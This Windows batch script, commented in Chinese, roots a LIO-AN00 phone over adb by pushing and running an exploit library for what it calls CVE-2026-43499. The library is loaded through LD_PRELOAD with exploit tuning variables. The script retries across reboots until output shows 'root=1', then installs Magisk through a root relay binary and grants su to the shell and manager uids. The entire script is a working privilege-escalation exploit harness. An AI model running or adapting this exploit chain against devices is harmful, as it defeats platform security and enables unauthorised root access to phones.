@echo off
chcp 65001 >nul 2>&1
setlocal enabledelayedexpansion
title 一键 root + Magisk - LIO-AN00
cd /d "%~dp0"

set "ADB=%USERPROFILE%\adb\adb.exe"
if not exist "%ADB%" set "ADB=adb"
set "ROUNDS=3"
if not "%~1"=="" set "ROUNDS=%~1"
set "MODZIP="
if not "%~2"=="" set "MODZIP=%~2"
set "RDIR=/data/local/tmp/magisk-adb"
set "OUTF=%TEMP%\repro_exp.txt"
set "ENVSTR=LD_PRELOAD=/data/local/tmp/cve.so EXP_LOG=1 ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=8 SVC_PERM=1 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 /system/bin/true"

rem ================= 日志 =================
set "LOGDIR=%~dp0logs"
if not exist "%LOGDIR%" mkdir "%LOGDIR%"
set "LOG=%LOGDIR%\oneclick_%RANDOM%%RANDOM%.log"
> "%LOG%" echo [oneclick] %DATE% %TIME%  ROUNDS=%ROUNDS% MOD=%MODZIP%

call :say "============================================================"
call :say "        一键 root + Magisk   LIO-AN00 / CVE-2026-43499"
call :say "============================================================"
call :say "  提权重试轮数: %ROUNDS%"
call :say "  日志文件: %LOG%"
if not "%MODZIP%"=="" call :say "  附带模块: %MODZIP%"
call :say ""

rem ============================================================
rem  阶段 0: 已有 root 就跳过提权
rem ============================================================
%ADB% push "%~dp0bin\hu" /data/local/tmp/hu <nul >> "%LOG%" 2>&1
%ADB% shell chmod 755 /data/local/tmp/hu <nul >> "%LOG%" 2>&1
%ADB% shell /data/local/tmp/hu -c id <nul > "%TEMP%\r_pre.txt" 2>nul
findstr /c:"uid=0" "%TEMP%\r_pre.txt" >nul 2>&1
if errorlevel 1 goto PHASE1
call :say "  [i] 检测到已有 root 通道（relay 还活着），跳过提权"
goto PHASE2

rem ============================================================
rem  阶段 1: 提权
rem ============================================================
:PHASE1
set /a ROUND=0

:TRY
set /a ROUND+=1
if %ROUND% GTR %ROUNDS% goto FAIL
call :say ""
call :say "---------- [阶段1] 提权  第 %ROUND%/%ROUNDS% 轮 ----------"

%ADB% shell getprop sys.boot_completed <nul > "%TEMP%\r_bc.txt" 2>nul
set "BC="
set /p BC=<"%TEMP%\r_bc.txt"
if not "%BC%"=="1" goto WAITBOOT

%ADB% shell rm -f /data/local/tmp/.cve_miscfops_poison /data/local/tmp/exp.log <nul >> "%LOG%" 2>&1
%ADB% push "%~dp0bin\cve-2026-43499" /data/local/tmp/cve.so <nul >> "%LOG%" 2>&1

call :say "  执行 exploit..."
%ADB% shell "%ENVSTR%" <nul > "%OUTF%" 2>&1
type "%OUTF%" >> "%LOG%" 2>nul

rem 成功判据：必须同时有 redirect live 和 root=1
rem （只有 redirect live 不够：CFI 失败时也会打 redirect live）
findstr /c:"redirect live" "%OUTF%" >nul 2>&1
if errorlevel 1 goto NO_PERMISSIVE
findstr /c:"root=1" "%OUTF%" >nul 2>&1
if errorlevel 1 goto NO_PERMISSIVE
findstr /c:"exploit completed" "%OUTF%" >nul 2>&1
if errorlevel 1 goto NO_PERMISSIVE

call :say "  [OK] 提权成功"
findstr /c:"redirect live" /c:"exploit completed" "%OUTF%"
findstr /c:"redirect live" /c:"exploit completed" "%OUTF%" >> "%LOG%"
findstr /c:"slide=" "%OUTF%" > "%~dp0logs\last_slide_line.txt" 2>nul

rem root 通道：只做提示。Magisk 还没装时 su 必然不可用，hu 也可能因为
rem exploit 的 relay 路径差异而暂时不可用 -- 都不作为失败依据。
%ADB% push "%~dp0bin\hu" /data/local/tmp/hu <nul >> "%LOG%" 2>&1
%ADB% shell chmod 755 /data/local/tmp/hu <nul >> "%LOG%" 2>&1
%ADB% shell /data/local/tmp/hu -c id <nul > "%TEMP%\r_id.txt" 2>nul
findstr /c:"uid=0" "%TEMP%\r_id.txt" >nul 2>&1
if not errorlevel 1 (
  call :say "  [OK] root 通道: hu (relay)"
  goto PHASE2
)
call :say "  [!] relay(hu) 不可用，但 exploit 已报成功 -- 继续尝试"
goto PHASE2

:NO_PERMISSIVE
call :say "  [x] 本轮失败（no redirect live / no root=1）"
findstr /c:"leak failed" /c:"cfi stage failed" "%OUTF%" 2>nul | findstr /v /c:"exploit completed"

:RETRY
if %ROUND% GEQ %ROUNDS% goto FAIL
call :say "  重启设备重试..."
rem exploit 可能让 adbd 断开，先重连再 reboot
rem 2026-12-02: 不再 kill-server/start-server：会重建整个 adb 服务端，某些环境下会丢掉设备
%ADB% reconnect >nul 2>&1
ping -n 3 127.0.0.1 >nul
%ADB% reboot <nul >> "%LOG%" 2>&1
ping -n 26 127.0.0.1 >nul
:WAITBOOT2
%ADB% shell getprop sys.boot_completed <nul > "%TEMP%\r_bc.txt" 2>nul
set "BC="
set /p BC=<"%TEMP%\r_bc.txt"
if not "%BC%"=="1" (
  ping -n 6 127.0.0.1 >nul
  goto WAITBOOT2
)
call :say "  已开机"
goto TRY

:WAITBOOT
call :say "  等待设备启动..."
ping -n 6 127.0.0.1 >nul
%ADB% shell getprop sys.boot_completed <nul > "%TEMP%\r_bc.txt" 2>nul
set "BC="
set /p BC=<"%TEMP%\r_bc.txt"
if not "%BC%"=="1" goto WAITBOOT
goto TRY

:FAIL
call :say ""
call :say "============================================================"
call :say "  [FAIL] %ROUNDS% 轮提权都失败"
call :say "  建议: 设备冷却 10-15 分钟后再试"
call :say "  日志: %LOG%"
call :say "============================================================"
echo.
pause
exit /b 1

rem ============================================================
rem  阶段 2: 装 Magisk
rem ============================================================
:PHASE2
call :say ""
call :say "---------- [阶段2] 安装 Magisk ----------"

if not exist "%~dp0bin\magisk-payload\arm64-v8a\magisk" goto NOPAYLOAD
if not exist "%~dp0bin\magisk-43499-device.sh" goto NOPAYLOAD

call :say "  确保 relay 客户端 hu 就位..."
%ADB% push "%~dp0bin\hu" /data/local/tmp/hu <nul >> "%LOG%" 2>&1
%ADB% shell chmod 755 /data/local/tmp/hu <nul >> "%LOG%" 2>&1

call :say "  部署 Magisk 文件..."
%ADB% shell mkdir -p %RDIR%/assets <nul >> "%LOG%" 2>&1
for %%f in (magisk magisk32 magiskboot magiskinit magiskpolicy busybox) do (
  %ADB% push "%~dp0bin\magisk-payload\arm64-v8a\%%f" "%RDIR%/%%f" <nul >> "%LOG%" 2>&1
)
for %%f in (addon.d.sh app_functions.sh boot_patch.sh module_installer.sh uninstaller.sh util_functions.sh) do (
  %ADB% push "%~dp0bin\magisk-payload\assets\%%f" "%RDIR%/assets/%%f" <nul >> "%LOG%" 2>&1
)
%ADB% push "%~dp0bin\magisk-43499-device.sh" "%RDIR%/setup.sh" <nul >> "%LOG%" 2>&1
%ADB% shell chmod -R 755 %RDIR% <nul >> "%LOG%" 2>&1

set "MODARG="
if "%MODZIP%"=="" goto DO_UP
call :say "  推送模块: %MODZIP%"
%ADB% push "%MODZIP%" /data/local/tmp/repro_module.zip <nul >> "%LOG%" 2>&1
if errorlevel 1 (
  call :say "  [!] 模块推送失败，只装 Magisk"
  goto DO_UP
)
set "MODARG= /data/local/tmp/repro_module.zip"

:DO_UP
call :say "  执行 Magisk live 安装（停/起 zygote，屏幕会闪）..."
%ADB% shell /data/local/tmp/hu sh %RDIR%/setup.sh up%MODARG% <nul > "%TEMP%\r_up.txt" 2>&1
>> "%LOG%" type "%TEMP%\r_up.txt"
findstr /c:"magiskd" "%TEMP%\r_up.txt" >nul 2>&1
for /f "usebackq delims=" %%l in ("%TEMP%\r_up.txt") do (
  echo %%l
  if not "%%l"=="" echo %%l>> "%LOG%"
)

%ADB% shell pm list packages <nul > "%TEMP%\r_pkg.txt" 2>nul
findstr /c:"com.topjohnwu.magisk" "%TEMP%\r_pkg.txt" >nul 2>&1
if not errorlevel 1 goto GETUID
call :say "  安装 Magisk 管理器..."
%ADB% install -r -g "%~dp0bin\Magisk-31.1.apk" <nul >> "%LOG%" 2>&1
:GETUID

%ADB% shell cmd package list packages -U com.topjohnwu.magisk <nul > "%TEMP%\r_uid.txt" 2>nul
set "MGRUID="
for /f "tokens=2 delims=:" %%a in ('findstr /c:"uid:" "%TEMP%\r_uid.txt"') do set "MGRUID=%%a"
if "%MGRUID%"=="" set "MGRUID=10120"
call :say "  授权 su（shell + 管理器 uid=%MGRUID%）..."
%ADB% push "%~dp0bin\grant.sh" /data/local/tmp/grant.sh <nul >> "%LOG%" 2>&1
%ADB% shell /data/local/tmp/hu sh /data/local/tmp/grant.sh 2000 %MGRUID% <nul >> "%LOG%" 2>&1

rem ============================================================
rem  阶段 3: 结果
rem ============================================================
call :say ""
call :say "============================================================"
call :say "  结果"
call :say "============================================================"
%ADB% shell /data/local/tmp/hu -c id <nul 2>&1 | findstr /c:"uid=0"
%ADB% shell /data/local/tmp/hu magisk -v <nul 2>&1
%ADB% shell /data/local/tmp/hu ls /debug_ramdisk/.magisk/zygisk <nul > "%TEMP%\r_z.txt" 2>nul
findstr /c:"No such" "%TEMP%\r_z.txt" >nul 2>&1
if errorlevel 1 (echo   Zygisk: 已启用) else (echo   Zygisk: 未启用)
%ADB% shell /data/local/tmp/hu ls /data/adb/modules <nul > "%TEMP%\r_m.txt" 2>nul
set "MODS="
set /p MODS=<"%TEMP%\r_m.txt"
if "%MODS%"=="" (echo   模块  : 无) else (echo   模块  : %MODS%)
echo.
if "%MODZIP%"=="" goto NEXT_HINT
echo   模块已装入，需要软重启生效:  soft_reboot.bat
goto END
:NEXT_HINT
echo   下一步:
echo     模块加载器.bat     装模块（拖入 zip）
echo     soft_reboot.bat    软重启
:END
call :say "============================================================"
call :say "  日志已保存: %LOG%"
echo.
pause
exit /b 0

:NOPAYLOAD
call :say "  [X] 缺少 payload"
pause
exit /b 1

rem ================= 双写输出 =================
:say
echo %~1
if not "%~1"=="" echo %~1>> "%LOG%"
goto :eof
